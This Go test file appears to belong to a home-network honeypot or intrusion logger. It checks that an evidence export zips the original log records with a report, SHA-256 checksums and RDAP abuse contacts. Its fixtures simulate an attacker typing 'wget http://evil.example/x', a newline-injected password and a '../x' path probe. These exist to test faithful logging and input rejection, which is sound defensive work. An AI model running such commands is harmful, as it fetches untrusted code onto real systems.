package main

import (
	"archive/zip"
	"bytes"
	"crypto/sha256"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestEvidence(t *testing.T) {
	registry := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		io.WriteString(w, `{"handle":"NET-1","name":"EXAMPLE-NET","country":"ZZ","startAddress":"203.0.113.0","endAddress":"203.0.113.255","entities":[{"roles":["registrant"],
			"vcardArray":["vcard",[["version",{},"text","4.0"],["fn",{},"text","Example ISP"]]],"entities":[{"roles":["abuse"],"vcardArray":["vcard",[["email",{},"text","abuse@isp.example"],["adr",{},"text",["","x"]]]]}]}]}`)
	}))
	defer registry.Close()
	defer func(u string) { rdapURL = u }(rdapURL)
	rdapURL = registry.URL + "/"

	const spy = "00:00:5e:00:53:99"
	path := filepath.Join(t.TempDir(), "log")
	theirs := `{"time":"2026-12-24T10:00:00.5+11:00","msg":"connect","remote":"192.0.2.57:4001","trap":"Telnet","mac":"` + spy + `"}
{"time":"2026-12-24T10:00:01+11:00","msg":"login","remote":"192.0.2.57:4001","client":"Telnet","user":"root","password":"a\nFAKE LINE"}
{"time":"2026-12-24T10:00:02+11:00","msg":"clue","remote":"192.0.2.57:4001","trap":"Telnet","what":"typed","text":"wget http://evil.example/x"}
`
	theirs = strings.ReplaceAll(theirs, "192.0.2.57", "10.0.0.57")
	os.WriteFile(path, []byte(`{"time":"2026-12-24T10:00:00Z","msg":"connect","remote":"10.0.0.5:1"}`+"\n"+theirs+
		`{"time":"2026-12-24T10:00:00Z","msg":"connect","remote":"[::ffff:203.0.113.9]:5555","trap":"SSH"}`+"\n"), 0o600)
	st, _ := loadState(filepath.Join(t.TempDir(), "n"))
	st.Devices[spy] = &device{IP: "10.0.0.99", profile: profile{Host: "spy-phone"}} // it has moved to another address since

	files := func(ip string) map[string]string {
		t.Helper()
		var buf bytes.Buffer
		if n, err := evidence(&buf, path, netip.MustParseAddr(ip), st, time.Now()); err != nil || n == 0 {
			t.Fatal(n, err)
		}
		z, err := zip.NewReader(bytes.NewReader(buf.Bytes()), int64(buf.Len()))
		if err != nil {
			t.Fatal(err)
		}
		out := map[string]string{}
		for _, f := range z.File {
			r, _ := f.Open()
			b, _ := io.ReadAll(r)
			out[f.Name] = string(b)
		}
		return out
	}
	home := files("10.0.0.57")
	if home["original-records.jsonl"] != theirs {
		t.Error("the records were changed or mixed up:", home["original-records.jsonl"])
	}
	for _, name := range []string{"report.txt", "original-records.jsonl"} {
		if !strings.Contains(home["SHA256SUMS.txt"], fmt.Sprintf("%x  %s", sha256.Sum256([]byte(home[name])), name)) {
			t.Error("wrong checksum for", name)
		}
	}
	for _, want := range []string{"2026-12-23 23:00:00.500 UTC  port 4001  connected", spy, "spy-phone", `"a\nFAKE LINE"`, "typed: wget http://evil.example/x", "within range"} {
		if !strings.Contains(home["report.txt"], want) {
			t.Errorf("missing %q in %s", want, home["report.txt"])
		}
	}
	away := files("203.0.113.9")["report.txt"]
	for _, want := range []string{"abuse: abuse@isp.example", "registrant: Example ISP", "registered in: ZZ", "port 5555"} {
		if !strings.Contains(away, want) {
			t.Errorf("missing %q in %s", want, away)
		}
	}
	h := dashboard(path, "", st, nil)
	for q, code := range map[string]int{"10.0.0.57": 200, "10.0.0.8": 404, "../x": 400} {
		r := httptest.NewRequest("GET", "/evidence?ip="+q, nil)
		r.Host = "localhost"
		w := httptest.NewRecorder()
		h.ServeHTTP(w, r)
		if w.Code != code {
			t.Error(q, w.Code)
		}
	}
	t.Log(home["report.txt"])
}
